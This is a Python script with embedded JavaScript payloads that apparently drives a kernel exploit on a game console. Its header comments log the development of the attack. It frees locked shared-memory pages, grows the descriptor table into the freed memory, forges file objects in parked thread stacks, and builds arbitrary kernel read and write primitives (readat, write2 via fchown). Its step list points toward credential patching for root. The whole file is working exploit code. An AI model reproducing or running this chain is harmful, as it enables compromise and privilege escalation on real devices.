# fd16.py — 2026-12-19 10:20 (from fd13.py): THE LIVE TABLE IN THE FREED PAGES, ITS SIZE CLASS EMPTIED FIRST. Growth in
#   stages with a scan after each; `block` proves the entry, `probe` is the first call through the file operations.
# fd13.py — 2026-12-19 00:01: THE SMALL LIVE TABLE IN THE FREED PAGES (pages qu… of v63), from what page qt showed.
#   What qt showed (read from the console's own log, 23:49–23:58): the one copy that made the table grow to its final size (number
#   10240) took 41 pages and NOT ONE came out of the freed range, while 15 of 48 and then 102 of 240 fresh thread stacks did — so a
#   LARGE table is served from somewhere else, and the copies at 10241 and past 10751 grew nothing. What qp showed (20:47–20:56): its
#   tables were allocated RIGHT AFTER its free while they were SMALL (64…1024 entries), and whole pages of them sat in the freed range.
#   So: the room; a 32 MiB victim (2,048 pages), written and touched; then ONE command: lock, read-only, truncate, a short wait,
#   copies of /dev/zero (each size the table passes through is a new table), parked threads. Then: write rights; which freed pages
#   hold a table; WHICH of them is the LIVE table (closed markers: a retired table does not change); 64 forged files in a parked
#   stack; F_GETFL; the read through them; the write forms 14.10 accepts; the credential, read first.
#   The table object: entries of 0x30 bytes and NO header on 14.10 (qp's dump page137: descriptor 0's entry, flags 0x800, at +0;
#   341 entries at stride 0x30): entry e lies at 0x30·e from the object's start, and a page p of it starts at the entry boundary
#   (p·0x4000) mod 0x30. (13.60's growth function puts the entries at +8 — the guide differs from the target here.)
#   Rules kept: every pipe write at most 0x800 bytes; no read_memory from JavaScript; nothing that changes a mapping's path;
#   MAP_FIXED never; results kept on the page (fdlib.js).
#   Steps: setup | victim | freegrow N [ms] | right | scan | more N | live | stack | block | kread A N | wtest | kwrite A V0 V1 |
#          cw A V | creds | credread N | rootf | patch | root0 | ids | q
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import fd4
import fd14
import fd15
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd16-state.json'
GADDR, PADDR, MB, KPAGE, ENTRY = 0x600000000, 0x610000000, 32, 0x4000, 0x30
PAGES = MB * 64
NSLOT, SLIDE, SHMOPS_14_00, FLAGS, SHM_IOCTL_4 = fd4.NSLOT, fd4.SLIDE, fd4.SHMOPS_14_00, fd4.FLAGS, fd4.SHM_IOCTL_4
CAP = 13952                                   # entries of the table after the one copy
WAIT = 0                                      # ms between the free and the copies: none — the tables must come while the freed pages are first in line (qp's did)
DUP, CLOSE, FCNTL, FCHOWN, FCHMOD, SETUID, GETUID, GETEUID, SETGID, GETGID, GETEGID, SETEUID = 41, 6, 92, 123, 124, 23, 24, 25, 181, 47, 43, 183
GETFL = 3


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def run(code, label, timeout=60.0):
    v = L.js(code, label, timeout)
    say(json.dumps(v, ensure_ascii=False)[:6000])
    return v


entry, fake, hexs = fd4.entry, fd4.fake, fd4.hexs
page_k, fd_of, off_of = fd4.page_k, fd4.fd_of, fd4.off_of


def stack_base(d, wrap, resume=fd4.RESUME):
    """a parked thread's stack names itself in its saved context: pcb_rbp at +0x3a60 is the page + 0x34b0 (three stacks agree);
    a fresh stack is poison below its frames, so the frame-pointer count of the first script is not used"""
    q = struct.unpack('<2048Q', d)
    base = q[0x3a60 // 8] - 0x34b0
    say('the stack page: +0x3a18 %016x (the wrapper + 5 is %016x); +0x34b8 %016x; +0x3a60 %016x; +0x3a68 %016x; +0x3a70 %016x; +0x3a78 %016x' % (
        q[0x3a18 // 8], wrap + 5, q[0x34b8 // 8], q[0x3a60 // 8], q[0x3a68 // 8], q[0x3a70 // 8], q[0x3a78 // 8]))
    if q[0x3a18 // 8] != wrap + 5:
        raise SystemExit('this is not the parked thread frame: +0x3a18 is not the wrapper + 5')
    if q[0x34b8 // 8] != fd4.S_EXPECTED:
        raise SystemExit('ANOTHER BOOT: the return into the switch is %016x, not %016x — the slide is not %x' % (q[0x34b8 // 8], fd4.S_EXPECTED, fd4.SLIDE))
    lo, hi = 0xffffff8000000000, 0xffffffe000000000
    if base & 0x3fff or q[0x3a68 // 8] != base + 0x3468 or q[0x3a78 // 8] != resume or not (lo <= base < hi):
        raise SystemExit('the saved context is not what three stacks of qs showed: base %016x' % base)
    return base
JS_GETFL, JS_KREAD, js_kwrite = fd4.JS_GETFL, fd4.JS_KREAD, fd4.js_kwrite

JS_SETUP = r'''
var F = globalThis.zkF = {G: 0x600000000, P: 0x610000000, LEN: 0x2000000, zero: -1, gc: -1, vfd: -1, room: -1};
var r = await zkOJob({c: [[5, ['q+0x100', 2, 0, 0, 0, 0]], [5, ['q+0x200', 2, 0, 0, 0, 0]], [482, [1, 2, 0, 0, 0, 0]]], e: [0, 1, 2], pre: [pre(0x100, '/dev/zero'), pre(0x200, '/dev/gc')]});
F.zero = Number(r.r[0]); F.gc = Number(r.r[1]); F.room = Number(r.r[2]);
if (F.zero < 0 || F.gc < 0 || F.room < 0) return {stop: 'an open refused', r: r.r, e: r.e};
r = await zkOJob({c: [[480, [F.room, 0x80000]], [477, [F.G, 0x80000, 0x33, 1, F.room, 0]]], e: [0, 1]});
if (r.r[0] !== '0' || r.r[1] === '-1') return {stop: 'the room was refused', r: r.r, e: r.e};
F.G = Number(r.r[1]);
F.CMD = F.G + 0x1000; F.IBD = F.G + 0x100; F.ARG = F.G + 0x300; F.TS = F.G + 0x800; F.SRCW = F.G + 0x10000; F.COARSE = F.G + 0x20000; F.WIN = F.G + 0x30000; F.FULL = F.G + 0x60000;
var pat = malloc(0x4000), po = pat - Number(zkOB), i;
for (i = 0; i < 2048; i++) stage_view.setBigUint64(po + 8 * i, 0x4141414141414141n);
F.pat = pat; F.offPat = po;
return {zero: F.zero, gc: F.gc, room: F.room, G: zkOHexN(F.G), asked: zkOHexN(0x600000000), ok: (F.G > 0)};
'''

JS_VICTIM = r'''
var F = globalThis.zkF, WANT = %d, PAGES = %d;
var r = await zkOJob({c: [[482, [1, 2, 0, 0, 0, 0]]], e: [0]});
F.vfd = Number(r.r[0]);
if (F.vfd < 0) return {stop: 'shm_open refused: ' + r.e};
r = await zkOJob({c: [[480, [F.vfd, F.LEN]], [477, [F.P, F.LEN, 0x11, 2, F.vfd, 0]]], e: [0, 1]});
if (r.r[0] !== '0' || r.r[1] === '-1') return {stop: 'size or mapping refused', r: r.r, e: r.e};
F.P = Number(r.r[1]);
var t0 = Date.now(), k, i, m, bad = -1, got = [];
for (k = 0; k < PAGES; k += 120) {
  m = Math.min(120, PAGES - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [4, [F.vfd, F.pat, 0x4000, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i] !== '16384') { bad = k + i; got.push([k + i, r.r[i]]); break; } }
  if (bad >= 0) return {stop: 'a write was short at page ' + bad, got: got};
}
bufs();
var c, g, pairs, sent, total = 0, low = [];
for (k = 0; k < PAGES; k += 256) {
  c = [];
  for (i = 0; i < 1024; i++) c.push([F.P + k * 0x4000 + i * 0x1000, F.COARSE + i * 0x40, 0x40]);
  g = await gpu(c, 150000000);
  if (g.r[0] !== '0') return {stop: 'the touch submit gave ' + g.r[0] + ' errno ' + g.e};
  pairs = [];
  for (i = 0; i < 16; i++) pairs.push([F.COARSE + i * 0x400, F.bufA + i * 0x400, 0x400]);
  await transfer(pairs);
  sent = 0;
  for (i = 0; i < 1024; i++) { if (stage_view.getBigUint64(F.offA + 8 * i, true) === 0x4141414141414141n) sent++; else if (low.length < 12) low.push(k * 4 + i); }
  total += sent;
  await sleep(20);
}
return {vfd: F.vfd, P: zkOHexN(F.P), asked: zkOHexN(WANT), as_asked: (F.P > 0 && (F.P %% 0x4000) === 0 && Math.abs(F.P - F.G) >= 0x4000000), pages: PAGES, sentinels: total, low: low, ms: Date.now() - t0};
''' % (PADDR, PAGES)


def js_freegrow(copies, thr, ctx, tid, wait):
    return r'''
var F = globalThis.zkF, t0 = Date.now(), r, r1, t1, t2, t3, n = 0, bad = -1, k, i, m, last = -1, made = 0, refused = '';
r = await zkOJob({c: [[203, [F.P, F.LEN]]], e: [0]});
if (r.r[0] !== '0') return {stop: 'mlock gave ' + r.r[0] + ' errno ' + r.e};
r1 = await zkOJob({c: [[74, [F.P, F.LEN, 0x13]], [480, [F.vfd, 0]]], e: [0, 1]});
t1 = Date.now();
while (Date.now() - t1 < %d) await sleep(1);
t2 = Date.now();
for (k = 0; k < %d; k += 120) {
  m = Math.min(120, %d - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [41, [F.zero]]; })});
  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; refused = r.r[i]; break; } last = r.r[i]; }
  made += (bad >= 0 ? i : m);
  if (bad >= 0) break;
}
t3 = Date.now();
for (k = 0; k < %d; k += 12) {
  r = await zkOJob({c: Array.from({length: 12}, function () { return [430, [%d, %d, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});
  for (i = 0; i < 12; i++) { if (r.r[i] === '0') n++; else break; }
}
return {free: {r: r1.r, e: r1.e}, copies: {made: made, last: last, bad: bad, refused: refused}, threads: n, free_ms: t1 - t0, wait_ms: t2 - t1, copies_ms: t3 - t2, threads_ms: Date.now() - t3};
''' % (wait, copies, copies, thr, ctx, tid)


JS_DRAIN = r'''
var F = globalThis.zkF, MB = %d, r, k, i, j, m, n = 0, bad = -1, A;
r = await zkOJob({mm: [MB * 0x100000]});
A = parseInt(String(r.ma).replace('0x', ''), 16);
if (!(A > 0)) return {stop: 'the drain mapping was refused', r: r};
var pages = MB * 16;
for (k = 0; k < pages; k += 120) {
  m = Math.min(120, pages - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function (v, j) { return [3, [F.zero, A + (k + j) * 0x4000, 0x4000, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i] !== '16384') { bad = k + i; break; } n++; }
  if (bad >= 0) break;
}
F.drain = A;
return {A: zkOHexN(A), pages: pages, filled: n, bad: bad};
'''

JS_SCAN = r'''
bufs();
var b, i, j, g, c, pairs, o, hits = [], st = [], want = %dn, PAY0 = 0x20007ffffffffffn, PAY1 = 0x40000000001fffffn;
function Q(x) { return x < 0x4000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x4000, true); }
for (b = 0; b < %d; b += 512) {
  c = [];
  for (i = 0; i < 512; i++) { c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]); c.push([F.P + (b + i) * 0x4000 + 0x3a18, F.WIN + 0x8000 + i * 8, 8]); }
  g = await gpu(c, 80000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: b, hits: hits, stk: st};
  await transfer([[F.WIN + 0x8000, F.bufA, 0x800], [F.WIN + 0x8800, F.bufA + 0x800, 0x800]]);
  for (i = 0; i < 512; i++) if (stage_view.getBigUint64(F.offA + 8 * i, true) === want) st.push(b + i);
  pairs = [];
  for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, (j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800), 0x800]);
  await transfer(pairs);
  for (i = 0; i < 512; i++) { for (o = 0; o <= 6; o += 1) { if (Q(i * 0x40 + 8 * o) === PAY0 && Q(i * 0x40 + 8 * (o + 1)) === PAY1) { hits.push([b + i, o * 8]); break; } } }
  await sleep(20);
}
var R = {hits: hits, stk: st};
globalThis.zkSC = R;
return R;
'''


JS_FREEONLY = r'''

var F = globalThis.zkF, r, r1, t0 = Date.now(), t1;
r = await zkOJob({c: [[203, [F.P, F.LEN]]], e: [0]});
if (r.r[0] !== '0') return {stop: 'mlock gave ' + r.r[0] + ' errno ' + r.e};
r1 = await zkOJob({c: [[74, [F.P, F.LEN, 0x13]], [480, [F.vfd, 0]]], e: [0, 1]});
t1 = Date.now();
return {free: {r: r1.r, e: r1.e}, free_ms: t1 - t0};

'''


JS_FREEGROW = r'''

var F = globalThis.zkF, r, r1, t0 = Date.now(), t1, n = 0, bad = -1, k, i, m, last = "", src = %d, N = %d;
r = await zkOJob({c: [[203, [F.P, F.LEN]]], e: [0]});
if (r.r[0] !== '0') return {stop: 'mlock gave ' + r.r[0] + ' errno ' + r.e};
r1 = await zkOJob({c: [[74, [F.P, F.LEN, 0x13]], [480, [F.vfd, 0]]], e: [0, 1]});
t1 = Date.now();
for (k = 0; k < N; k += 120) {
  m = Math.min(120, N - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [41, [src]]; })});
  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; break; } last = r.r[i]; }
  n += (bad >= 0 ? i : m);
  if (bad >= 0) break;
  if ((k %% 360) === 240) await sleep(40);
}
return {free: {r: r1.r, e: r1.e}, free_ms: t1 - t0, n: n, bad: bad, last: last, ms: Date.now() - t0};

'''



def context(g, cell, start, rax, fd, iovp, n):
    # the page's own thread context with OUR chain as the stack: the thread begins with one call
    c = bytearray(L.thread_context(cell, start, g['wrap']))
    for off, val in ((0x78, rax), (0x48, fd), (0x50, iovp), (0x58, n), (0xf8, start)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


JS_SCANH = r'''
bufs();
var b, i, j, g, c, pairs, o, v, hits = [], full, WANT = 0x0000ffffffffffffn;
function Q(x) { return x < 0x4000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x4000, true); }
for (b = 0; b < %d; b += 512) {
  c = [];
  for (i = 0; i < 512; i++) c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]);
  g = await gpu(c, 80000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: b, hits: hits};
  pairs = [];
  for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, (j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800), 0x800]);
  await transfer(pairs);
  for (i = 0; i < 512; i++) { full = 0; for (o = 0; o < 8; o++) { v = Q(i * 0x40 + 8 * o); if (v === WANT) full++; } if (full === 8) hits.push(b + i); }
  await sleep(20);
}
var R = {hits: hits};
globalThis.zkSH = R;
return R;

'''


JS_CLOSEALL = r'''
var fds = [%s], r, k, m, i, shut = 0, bad = [];
for (k = 0; k < fds.length; k += 120) {
  m = Math.min(120, fds.length - k);
  r = await zkOJob({nd: 1, c: fds.slice(k, k + m).map(function (f) { return [6, [f, 0, 0, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i] === '0') shut++; else if (bad.length < 8) bad.push(fds[k + i] + ':' + r.r[i]); }
}
return {shut: shut, bad: bad};
'''


JS_PIPES = r'''
var F = globalThis.zkF, N = %d, r, k, m, i, fds = [], bad = -1, refused = '', pre = [], c = [], t0 = Date.now();
for (k = 0; k < N; k += 120) {
  m = Math.min(120, N - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [42, [0, 0, 0, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; refused = r.r[i]; break; } fds.push(Number(r.r[i])); }
  if (bad >= 0) break;
}
var wrote = 0, short = -1;
for (k = 0; k < fds.length; k += 120) {
  m = Math.min(120, fds.length - k);
  pre = []; c = [];
  for (i = 0; i < m; i++) { pre.push([0x2000 + 16 * i, hexs(String.fromCharCode(k + i & 255, k + i >> 8, 0, 0, 0x45, 0x50, 0x49, 0x50, k + i & 255, k + i >> 8, 0, 0, 0x46, 0x50, 0x49, 0x50))]); c.push([4, [fds[k + i] + 1, 'q+0x' + (0x2000 + 16 * i).toString(16), 16, 0, 0, 0]]); }
  r = await zkOJob({nd: 1, pre: pre, c: c});
  for (i = 0; i < m; i++) { if (r.r[i] === '16') wrote++; else { short = k + i; break; } }
  if (short >= 0) break;
}
F.pfds = fds;
return {made: fds.length, first: fds[0], last: fds[fds.length - 1], bad: bad, refused: refused, wrote: wrote, short: short, ms: Date.now() - t0};
'''

JS_SCANP = r'''
bufs();
var b, i, j, g, c, pairs, o, v, hits = [], magic = %sn;
function Q(x) { return x < 0x4000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x4000, true); }
for (b = 0; b < %d; b += 512) {
  c = [];
  for (i = 0; i < 512; i++) c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]);
  g = await gpu(c, 80000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: b, hits: hits};
  pairs = [];
  for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, (j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800), 0x800]);
  await transfer(pairs);
  for (i = 0; i < 512; i++) { for (o = 0; o < 8; o++) { v = Q(i * 0x40 + 8 * o); if ((v >> 32n) === magic) hits.push([b + i, o * 8, Number(v & 0xffffffffn)]); } }
  await sleep(20);
}
var R = {hits: hits};
globalThis.zkSP = R;
return R;
'''


def readat(st, a, n):
    """n dwords at kernel address a through the forged files"""
    assert 1 <= n <= NSLOT
    b = st['block']
    L.poke(st['stack']['stale'], 0x1000, b''.join(fake((a + 4 * i - 0xbc) & 0xffffffffffffffff, st['fops']) for i in range(NSLOT)))
    v = L.js(JS_KREAD % (b['b0'], n, SHM_IOCTL_4), 'read %d dwords at %#x' % (n, a), 60.0)
    if not (isinstance(v, dict) and v.get('bad') == [] and len(v.get('v', [])) == n):
        raise SystemExit('the read did not answer: %s' % json.dumps(v)[:300])
    st.setdefault('reads', []).append([a, n, v['v']])
    return v['v']


def write2(st, a, w0, w1, slot=NSLOT - 1):
    """two dwords at kernel address a through ONE fchown on forged file SLOT (fchown writes at f_data+0x14 and +0x18)"""
    b = st['block']
    if (w0 & 0xffffffff) == 0xffffffff or (w1 & 0xffffffff) == 0xffffffff:
        raise SystemExit('a dword of 0xffffffff means "unchanged" to fchown: it cannot be written this way (address %#x)' % a)
    L.poke(st['stack']['stale'], 0x1000 + 0x40 * slot, fake((a - 0x14) & 0xffffffffffffffff, st['fops']))
    v = L.js(js_kwrite([(b['b0'] + slot, FCHOWN, [b['b0'] + slot, w0 & 0xffffffff, w1 & 0xffffffff, 0, 0, 0])]), 'fchown: two dwords at %#x' % a, 60.0)
    st.setdefault('writes', []).append([a, w0 & 0xffffffff, w1 & 0xffffffff, v])
    return v


def ruler_of(k):
    """the descriptor whose entry starts table page k"""
    o = (-0x10 * k) % ENTRY
    return (k * KPAGE + o) // ENTRY, o


def main():
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    st = load()
    say('fd13.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; module %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls'), ping.get('done')))
    assert ping.get('run') not in ('44:294', '44:295', '44:296', '44:298'), 'a stale answer from a dead page: this script is for the page AFTER qs'
    if ping.get('run') != st.get('run'):
        st = {'run': ping.get('run'), 'slide': SLIDE}
        save(st)

    if step == 'setup':
        v = run(JS_SETUP, 'fd11 setup')
        if not v.get('ok'):
            raise SystemExit('the set-up did not give what was asked: %s' % v)
        st.update(zero=int(v['zero']), gc=int(v['gc']), room=int(v['room']), G=int(v['G'], 16))
        say('the room came at %s (asked %s)%s' % (v['G'], v['asked'], '' if v['G'] == v['asked'] else ' — not the hint; the scripts use the address the kernel gave'))
    elif step == 'pregrow':
        v = L.dups(1, st['zero'])                       # the first free descriptor: ONE copy tells it
        f0 = int(v['last'])
        if f0 > 10239:
            raise SystemExit('the first free descriptor is %d: the table has already grown' % f0)
        say('the first free descriptor is %d: %d copies bring the table to its edge (10240)' % (f0, 10239 - f0 + 1))
        if f0 < 10239:
            v = L.dups(10239 - f0, st['zero'])          # never past 10239: the growth must come AFTER the free
        if v['last'] != '10239':
            raise SystemExit('the table is not at 10240 descriptors: the last copy is fd %s' % v['last'])
        st['fds'] = 10240
    elif step == 'victim':
        v = run(JS_VICTIM, 'fd11 victim (32 MiB, written and touched)', 120.0)
        if v.get('stop') or v.get('threw') or v.get('sentinels') != PAGES * 4 or not v.get('as_asked'):
            raise SystemExit('the victim is not as asked: %s' % json.dumps(v)[:400])
        st['vfd'], st['P'] = int(v['vfd']), int(v['P'], 16)
        say('the victim is mapped at %s (asked %s), its descriptor is %d' % (v['P'], v['asked'], st['vfd']))
    elif step == 'vhave':
        """the victim already on the page (its descriptor and its mapping, from the answer of the victim step): recorded, not made again"""
        st['vfd'], st['P'] = int(sys.argv[2], 0), int(sys.argv[3], 0)
        say('the victim on the page: descriptor %d, mapped at %#x' % (st['vfd'], st['P']))
    elif step == 'holders':
        # N threads parked in poll(fds, nfds, 0, NULL) with every fd = -1: the kernel copies the array into ONE object of
        # 8*nfds bytes and keeps it while the thread waits (14.22's kern_poll, read 2026-12-19 10:36 — a guide; the console
        # decides). They hold N objects of one size class for as long as this page lives, so that the cache of that class is
        # empty when the table grows into it (the previous page leaves its tables, pipes and objects behind).
        # 8*nfds: 16,000 (2000) = the 16 KiB class; 32,000 (4000) = 32 KiB; 65,536 (8192) = 64 KiB; 96,000 (12000) = 128 KiB
        n, nfds = int(sys.argv[2], 0), int(sys.argv[3], 0)
        watched = -1                                     # a descriptor every holder watches (POLLIN): 'pipe' makes one
        if len(sys.argv) > 4:
            if sys.argv[4] == 'pipe':
                w = run(fd15.JS_PIPES % 1, 'fd16 the pipe the holders watch', 60.0)
                if w.get('threw') or w.get('bad', -1) >= 0:
                    raise SystemExit('the pipe was refused: %s' % json.dumps(w)[:300])
                watched = w['fds'][0]
            else:
                watched = int(sys.argv[4], 0)
        assert 12 <= n <= 1200 and n % 12 == 0 and 33 <= nfds <= 16000
        POLL = 209                                   # sysent-names-13.60.csv: 209,poll
        g = L.gadgets()
        R = int(kwalk.real_send(dict(c=[], mm=[0x40000]), 'the room of the holders', 40.0)['ma'], 16)
        if not (R > 0):
            raise SystemExit('the room was refused')
        ARR, CTX, TID, CELL, start = R + 0x10000, R + 0x1000, R + 0xe000, R + 0xe100, R + 0xf100
        assert 8 * nfds <= 0x30000
        for off in range(0, 8 * nfds, 0x800):        # every descriptor -1: poll ignores them and waits for good
            L.write_mem(ARR + off, b'\xff' * min(0x800, 8 * nfds - off), 'the descriptor array of the holders +%#x' % off)
        if watched >= 0:                              # measured 10:39: with every fd -1 the call returns 0 at once
            L.write_mem(ARR, struct.pack('<Ihh', watched, 1, 0), 'the first entry: the watched descriptor, POLLIN')
        L.write_mem(start, fd15.chain2(g, dict(CELL=CELL, TOP=start + 0x60))[0], 'the chain of a returning thread')
        # poll's third argument is the timeout in MILLISECONDS: -1 waits for good (10:46 — until then a 0 was passed,
        # which is "return at once"; the guide's fourth argument is ppoll's, not poll's)
        L.write_mem(CTX, context(g, CELL, start, POLL, ARR, nfds, (1 << 64) - 1), 'the context of the holders')
        L.write_mem(CELL, b'\xee' * 8, 'the cell, a value that is no return')
        v = run(fd14.JS_PARK % (CTX, TID, n, 0), 'fd16 %d holder threads (poll of %d descriptors)' % (n, nfds), 400.0)
        if v.get('threw') or v.get('bad', -1) >= 0:
            raise SystemExit('the holders stopped: %s' % json.dumps(v)[:300])
        st.setdefault('holders', {})[str(nfds)] = st.get('holders', {}).get(str(nfds), 0) + v['n']
        save(st)
        say('%d holders of %d descriptors (%d bytes, watching %d) parked (%s ms); held now: %s' % (v['n'], nfds, 8 * nfds, watched, v.get('ms'), st['holders']))
        time.sleep(1.0)
        cell = L.pieces(CELL, 8)
        if cell != b'\xee' * 8:
            say('A HOLDER CAME BACK (its call ended with %s): this size is NOT held' % cell.hex())
    elif step == 'free':
        # with a count, the copies follow the free INSIDE the same command (the table then grows on the freeing thread
        # while the freed pages are first in line); without one, nothing follows and the copies are the step `grow`
        if len(sys.argv) > 2:
            want = int(sys.argv[2], 0)
            last0 = st.get('last', st['vfd'] + 1)
            assert want > last0 and want <= 16000
            v = run(JS_FREEGROW % (st['zero'], want - last0), 'fd16 free, then copies up to descriptor %d' % want, 200.0)
        else:
            v = run(JS_FREEONLY, 'fd16 free', 60.0)
        if v.get('stop') or v.get('threw') or v['free']['r'] != ['0', '0']:
            raise SystemExit('the free did not happen: %s' % json.dumps(v)[:300])
        st['freed'] = v
        say('freed in %d ms' % v['free_ms'])
        if v.get('n') is not None:
            st['last'] = int(v['last'])
            save(st)
            say('%d copies made right behind the free (%d ms for all); the last descriptor is now %d' % (v['n'], v['ms'], st['last']))
    elif step == 'grow':
        want = int(sys.argv[2], 0)
        last = st.get('last', st['vfd'] + 1)
        assert want > last and want <= 16000, 'the copies go from %d to %d' % (last, want)
        v = L.dups(want - last, st['zero'])
        st['last'] = int(v['last'])
        say('the last descriptor is now %d' % st['last'])
    elif step == 'pipesn':
        n = int(sys.argv[2], 0)
        assert 1 <= n <= 120
        v = run(fd15.JS_PIPES % n, 'fd16 %d pipes (the 64 KiB class)' % n, 120.0)
        if v.get('threw') or v.get('bad', -1) >= 0 or v.get('made') != n:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:300])
        st['last'] = v['fds'][-1] + 1
        say('%d pipes: descriptors %d…%d; the last descriptor is now %d' % (n, v['fds'][0], v['fds'][-1] + 1, st['last']))
    elif step == 'sel':
        n = int(sys.argv[2], 0)
        g = L.gadgets()
        room = L.thread_room(g)
        v = L.spray(room, n)
        if v.get('bad', -1) >= 0 and v['n'] < 1:
            raise SystemExit('no select thread was made')
        say('%d select threads parked (their stacks are the places for the forged files)' % v['n'])
    elif step == 'drain':
        """optional, before the free: fill N MiB of anonymous memory with zeros read from /dev/zero, so that few free pages are
        left when the victim's pages are freed (use only if a page's tables did not land)"""
        mb = int(sys.argv[2], 0)
        assert 8 <= mb <= 256
        v = run(JS_DRAIN % mb, 'fd13 drain %d MiB' % mb, 200.0)
        if v.get('stop') or v.get('bad', -1) >= 0:
            raise SystemExit('the drain stopped: %s' % json.dumps(v)[:300])
        say('drained: %d MiB of anonymous memory filled at %s' % (mb, v['A']))
    elif step == 'more':
        want = int(sys.argv[2], 0)
        assert want > st.get('last', 20)
        v = L.dups(want - st.get('last', 20), st['zero'])         # the next copy takes last + 1
        st['last'] = int(v['last'])
        save(st)
        say('the last descriptor is now %d' % st['last'])
    elif step == 'pipes':
        """N pipes made NOW and a tagged 16-byte pattern written into each: their buffers are kernel allocations of one size
        class (16 KiB in the 13.60 family); `scanp` then shows which of them came out of the freed pages"""
        n = int(sys.argv[2], 0)
        assert 1 <= n <= 480
        v = run(JS_PIPES % n, 'fd13 pipes %d' % n, 300.0)
        if v.get('threw') or v.get('stop') or v.get('bad', -1) >= 0 or v.get('short', -1) >= 0:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:400])
        st['pipes'] = dict(made=v['made'], first=v['first'], last=v['last'])
        save(st)
        say('pipes: %d made (descriptors %d…%d), %d patterns written (%d ms)' % (v['made'], v['first'], v['last'], v['wrote'], v['ms']))
    elif step == 'scanp':
        g = L.gadgets()
        st['wrap'] = g['wrap']
        v = run(JS_SCANP % ('0x50495045', PAGES), 'fd13 scanp (pipe patterns in the freed set)', 120.0)
        if not isinstance(v, dict) or 'hits' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        st['pipe_pages'] = v['hits']
        say('PIPE PATTERN PAGES %d: %s' % (len(v['hits']), v['hits'][:24]))
    elif step == 'right':
        r, _ = L.call([(74, [st['P'], MB << 20, 0x33], 'e')], 'mprotect P +GPU write')
        if r[0] != 0:
            raise SystemExit('the right was not given')

    elif step == 'scanh':
        # which freed pages hold a poll object (made by the holders AFTER the free): the table's own size classes or none
        v = run(JS_SCANH % PAGES, 'fd16 scanh (poll objects in the freed set)', 120.0)
        if not isinstance(v, dict) or 'hits' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        st['poll_pages'] = v['hits']
        say('POLL OBJECT PAGES %d: %s' % (len(v['hits']), v['hits'][:40]))
    elif step == 'scan':
        g = L.gadgets()
        st['wrap'] = g['wrap']
        v = run(JS_SCAN % (g['wrap'] + 5, PAGES), 'fd13 scan (table pages and stacks in the freed set)', 120.0)
        if not isinstance(v, dict) or 'hits' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        pages = sorted(set(h[0] for h in v['hits']))
        st['table_pages'], st['stack_pages'] = pages, v['stk']
        say('TABLE PAGES %d: %s' % (len(pages), pages))
        say('   first entries: %s' % ['%d:+%#x' % tuple(h) for h in v['hits'][:16]])
        say('STACK PAGES %d: %s' % (len(v['stk']), v['stk'][:16]))
    elif step == 'live':
        """which table-like freed page is the LIVE table: markers (descriptors 100, 500, 900 …) are closed and a page that
        shows the gap at 8 + 0x30·c − 0x4000·p is table page p (a retired table does not change)"""
        pages = st['table_pages']
        if not pages:
            raise SystemExit('no table-like page among the freed pages: more N (another growth) or the next page')
        last = st.get('last', 0)
        marks = [c for c in range(100, last - 70, 100)]          # every page of the table gets three or four
        if not marks:
            raise SystemExit('too few descriptors (%d) for a marker' % last)
        v = L.js(JS_CLOSEALL % ', '.join(str(x) for x in marks), 'close the markers %s' % marks, 60.0)
        say('markers closed: %d of %d; not closed: %s' % (v.get('shut', 0), len(marks), v.get('bad')))
        v = L.js(fd4.js_pagescan(pages), 'fd13 pagescan %d pages' % len(pages), 400.0)
        if isinstance(v, dict) and (v.get('threw') or v.get('stop')):
            raise SystemExit('the pagescan stopped: %s' % json.dumps(v)[:500])
        maps = {}
        for info in v:
